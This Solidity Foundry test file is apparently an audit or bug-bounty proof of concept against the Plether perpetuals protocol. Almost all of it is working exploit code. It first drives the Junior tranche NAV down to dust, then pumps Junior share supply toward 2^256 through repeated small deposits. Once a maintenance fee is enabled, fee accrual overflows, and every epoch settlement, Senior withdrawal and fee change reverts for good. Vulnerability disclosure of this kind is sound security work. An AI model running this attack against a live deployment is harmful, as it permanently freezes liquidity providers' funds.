
// SPDX-License-Identifier: AGPL-3.0
pragma solidity 0.8.35;

import {BasePerpTest} from "target/perps/test/perps/BasePerpTest.sol";
import {CfdTypes} from "@plether/perps/CfdTypes.sol";
import {IHousePool} from "@plether/perps/interfaces/IHousePool.sol";
import {TrancheVault} from "@plether/perps/TrancheVault.sol";
import {SafeCast} from "@openzeppelin/contracts/utils/math/SafeCast.sol";
import {Math} from "@openzeppelin/contracts/utils/math/Math.sol";
import {console2} from "forge-std/console2.sol";

/// Place at packages/perps/test/perps/JuniorFeeSupplyOverflowPermanentFreeze.t.sol and run:
///   forge test --root packages/perps --match-path test/perps/JuniorFeeSupplyOverflowPermanentFreeze.t.sol -vv
/// Variant of the dust-NAV supply pump with the Junior maintenance fee enabled: once raw supply is within the
/// pending-fee headroom of 2^256, accruedTotalSupply() overflows. Every settle, every Junior mint/burn and the fee
/// finalize (which checkpoints first) revert permanently - no honest deposit is needed and weekends do not help.
/// Junior share supply can be pumped geometrically while Junior NAV sits at dust (post-loss, Senior at HWM).
/// Each cycle: deposit d at Junior NAV x (dust) -> mints d*(N+1000)/(x+1) shares; the Senior coupon then drains d.
/// Once supply is near 2^256, every Junior deposit activation overflows and reverts the whole settleLpEpoch.
contract PocTest is BasePerpTest {

    address JA = address(0x1A1);
    address SA = address(0x5A1);
    address T = address(0x7A1);
    address T2 = address(0x7A2);
    address ATK = address(0xA77);
    address H = address(0x4A1);

    uint256 constant YEAR = 365 days;
    uint256 constant TARGET = type(uint256).max - type(uint256).max / 5000; // 99.98 %
    address constant FEE_R = address(0xFEE1);
    uint256 constant FEE_APR_BPS = 1000; // 10 % nominal APR, cap is 10_000

    function _initialJuniorDeposit() internal pure override returns (uint256) {
        return 0;
    }

    function setUp() public override {
        super.setUp();
        _fundJunior(JA, 250_000e6);
        _fundSenior(SA, 750_000e6);
    }

    function _markAt(
        uint256 px,
        uint256 ts
    ) internal {
        if (ts <= engine.lastMarkTime()) {
            ts = uint256(engine.lastMarkTime()) + 1;
        }
        if (vm.getBlockTimestamp() < ts) {
            vm.warp(ts);
        }
        vm.prank(address(router));
        engine.updateMarkPrice(px, SafeCast.toUint64(vm.getBlockTimestamp()));
    }

    function _mark(
        uint256 px
    ) internal {
        _markAt(px, vm.getBlockTimestamp() + 1);
    }

    function _projJ() internal view returns (uint256 j) {
        (, j) = pool.getPendingDepositTrancheState();
    }

    function _due(
        uint256 s,
        uint256 dt
    ) internal view returns (uint256) {
        return (s * pool.seniorRateBps() * dt) / (10_000 * YEAR);
    }

    function settleExt() external returns (IHousePool.LpEpochSettlementResult memory) {
        return _settleLpEpochForTest();
    }

    // ---------------- honest junior loss leaving dust ----------------
    function _lossSequence(
        uint256 units
    ) internal {
        _mark(1.7e8);
        if (units > 0) {
            _close(T, CfdTypes.Side.SHORT, units * 100e18, 1.7e8);
        }
        _mark(1e8);
        if (units < 4000) {
            _close(T, CfdTypes.Side.SHORT, (4000 - units) * 100e18, 1e8);
        }
    }

    function _wipeToDust() internal returns (uint256 units) {
        vm.warp(vm.getBlockTimestamp() + 2 hours);
        _fundTrader(T, 600_000e6);
        _mark(1e8);
        _open(T, CfdTypes.Side.SHORT, 400_000e18, 300_000e6, 1e8);
        // binary search the largest realized-loss chunk count that leaves Junior > 0
        uint256 lo = 0;
        uint256 hi = 4000;
        while (lo < hi) {
            uint256 mid = (lo + hi + 1) / 2;
            uint256 snap = vm.snapshotState();
            _lossSequence(mid);
            uint256 j = _projJ();
            vm.revertToStateAndDelete(snap);
            if (j > 0) {
                lo = mid;
            } else {
                hi = mid - 1;
            }
        }
        units = lo;
        _lossSequence(units);
        // a small senior exit gives the settle progress so the loss is reconciled into stored principal
        vm.prank(SA);
        seniorVault.requestRedeem(1e9, SA, SA);
        _markAt(1e8, vm.getBlockTimestamp() + 2 hours);
        require(_projJ() > 0, "dust gone");
        _settleLpEpochForTest();
    }

    // ---------------- attacker supply pump ----------------
    function _pump() internal returns (uint256 cycles, uint256 spent) {

        settlementToken.mint(ATK, 1_000_000e6);
        vm.prank(ATK);
        settlementToken.approve(address(juniorVault), type(uint256).max);
        uint256 rate = pool.seniorRateBps();
        while (juniorVault.totalSupply() < TARGET / 2) {
            uint256 J = pool.juniorPrincipal();
            uint256 S = pool.seniorPrincipal();
            uint256 t0 = pool.lastSeniorCouponCheckpointTime();
            uint256 N = juniorVault.accruedTotalSupply(); // pricing supply incl. pending fee
            require(J > 0 && S == pool.seniorHighWaterMark(), "precondition");
            // smallest reachable junior NAV x at the next settle: largest dt with coupon < J
            uint256 dtMax = (J * 10_000 * YEAR - 1) / (S * rate);
            uint256 d = _due(S, 3 hours);
            if (d < 1e6) d = 1e6;
            uint256 x = J - _due(S, dtMax);
            uint256 dt = dtMax;
            uint256 dBound = Math.mulDiv(TARGET - N, x + 1, N + 1000);
            if (d > dBound) {
                // final cycle: 1 USDG, raise x so supply lands at ~TARGET
                d = 1e6;
                uint256 xT = Math.mulDiv(d, N + 1000, TARGET - N) + 1;
                dt = ((J - xT) * 10_000 * YEAR) / (S * rate);
                x = J - _due(S, dt);
                // x moves ~1.9k atoms per second of coupon; fine-tune with the deposit size instead (1 atom of d
                // ~ 1e-6 of max supply)
                uint256 dFine = Math.mulDiv(TARGET - N, x + 1, N + 1000);
                if (dFine >= 1e6) d = dFine;
            }
            vm.prank(ATK);
            uint256 reqId = juniorVault.requestDeposit(d, ATK, ATK);
            uint256 tSettle = t0 + dt;
            require(tSettle >= juniorVault.depositEpochStart(reqId), "settle before maturity");
            _markAt(1e8, tSettle);
            require(!engine.isOracleFrozen(), "frozen");
            uint256 pj = _projJ();
            require(pj == x, "x model");
            _settleLpEpochForTest();
            uint256 claimable = juniorVault.claimableDepositRequest(reqId, ATK);
            require(claimable == d, "not activated");
            vm.prank(ATK);
            juniorVault.claimDeposit(reqId, claimable, ATK, ATK);
            spent += d;
            cycles++;
            console2.log("cycle", cycles);
            console2.log("  junior NAV at activation x (atoms)", x);
            console2.log("  deposit d (atoms)", d);
            console2.log("  junior supply after", juniorVault.totalSupply());
        }
    }

    function openProbe() external {
        _open(T2, CfdTypes.Side.LONG, 100_000e18, 20_000e6, 1e8);
    }

    function settleSeniorProbe() external view returns (uint256) {
        return seniorVault.totalAssets();
    }

    function test_junior_fee_accrual_overflow_blocks_epoch_settlement_N06_feeOverflowPermanentFreeze() public {
        _wipeToDust();
        assertEq(pool.seniorPrincipal(), pool.seniorHighWaterMark(), "senior unimpaired");
        assertGt(pool.juniorPrincipal(), 0, "junior dust > 0");
        uint256 t0 = vm.getBlockTimestamp();
        (uint256 cycles, uint256 spent) = _pump();
        console2.log("pump cycles", cycles);
        console2.log("attacker USDG spent (moved to senior as coupon)", spent);
        console2.log("hours elapsed", (vm.getBlockTimestamp() - t0) / 3600);
        uint256 N = juniorVault.totalSupply();
        console2.log("raw junior supply", N);
        console2.log("headroom to 2^256 (units of 1e-7 of max)", Math.mulDiv(type(uint256).max - N, 10_000_000, type(uint256).max));

        // the pool owner enables an ordinary 10 % Junior maintenance fee through the real 72 h timelock
        juniorVault.proposeMaintenanceFeeConfig(FEE_APR_BPS, FEE_R);
        vm.warp(juniorVault.maintenanceFeeConfigActivationTime());
        juniorVault.finalizeMaintenanceFeeConfig();
        console2.log("fee apr bps", juniorVault.maintenanceFeeAprBps());
        console2.log("pending fee shares now", juniorVault.pendingMaintenanceFeeShares());

        // a Senior LP (no Junior involvement) asks to exit 10 %
        uint256 sShares = seniorVault.maxRequestRedeem(SA) / 10;
        vm.prank(SA);
        seniorVault.requestRedeem(sShares, SA, SA);
        uint256 seniorVaultBal0 = settlementToken.balanceOf(address(seniorVault));
        uint256 seniorPrincipal0 = pool.seniorPrincipal();

        // just let time pass; nobody deposits
        uint256 hoursToOverflow;
        for (uint256 h = 1; h <= 200; h++) {
            vm.warp(vm.getBlockTimestamp() + 1 hours);
            try juniorVault.accruedTotalSupply() returns (uint256) {}
            catch {
                hoursToOverflow = h;
                break;
            }
        }
        assertGt(hoursToOverflow, 0, "accrued supply overflowed");
        console2.log("hours after fee finalize until accruedTotalSupply() reverts", hoursToOverflow);

        // every settle reverts, weekday AND weekend, for a full week
        uint256 attempts;
        uint256 reverts;
        uint256 frozenAttempts;
        bytes memory lastErr;
        for (uint256 h = 0; h < 168; h++) {
            vm.warp(vm.getBlockTimestamp() + 1 hours);
            if (!engine.isOracleFrozen()) {
                vm.prank(address(router));
                try engine.updateMarkPrice(1e8, SafeCast.toUint64(vm.getBlockTimestamp())) {} catch {}
            } else {
                frozenAttempts++;
            }
            attempts++;
            try this.settleExt() {}
            catch (bytes memory e) {
                reverts++;
                lastErr = e;
            }
        }
        console2.log("settle attempts over 7 days", attempts);
        console2.log("  of which in oracle-frozen weekend window", frozenAttempts);
        console2.log("  reverted", reverts);
        console2.logBytes(lastErr);
        assertEq(reverts, attempts, "every settle reverts");
        assertGt(frozenAttempts, 0, "weekend covered");
        assertEq(settlementToken.balanceOf(address(seniorVault)), seniorVaultBal0, "senior exit never funded");
        assertEq(pool.seniorPrincipal(), seniorPrincipal0, "senior principal stuck in pool");

        // views used by integrators/UIs revert too
        try this.settleSeniorProbe() returns (uint256 a) {
            console2.log("senior totalAssets still readable", a);
        } catch {
            console2.log("senior totalAssets() reverts");
        }

        // probes (informational): trading and a fresh senior deposit request
        vm.warp(vm.getBlockTimestamp() + 48 hours);
        if (engine.isOracleFrozen()) vm.warp(vm.getBlockTimestamp() + 48 hours);
        _mark(1e8);
        _fundTrader(T2, 100_000e6);
        try this.openProbe() {
            console2.log("probe: trader open still works");
        } catch {
            console2.log("probe: trader open reverts");
        }
        settlementToken.mint(H, 10_000e6);
        vm.startPrank(H);
        settlementToken.approve(address(seniorVault), 10_000e6);
        try seniorVault.requestDeposit(10_000e6, H, H) {
            console2.log("probe: senior requestDeposit accepted (will never activate)");
        } catch {
            console2.log("probe: senior requestDeposit reverts");
        }
        vm.stopPrank();

        // owner tries to switch the fee off: finalize checkpoints the old rate first -> mint overflows
        juniorVault.proposeMaintenanceFeeConfig(0, address(0));
        vm.warp(juniorVault.maintenanceFeeConfigActivationTime());
        vm.expectRevert(abi.encodeWithSelector(bytes4(0x4e487b71), uint256(0x11)));
        juniorVault.finalizeMaintenanceFeeConfig();
        console2.log("owner cannot disable the fee: finalize reverts Panic(0x11)");
        console2.log("senior principal frozen (USDG atoms)", seniorPrincipal0);
    }
}
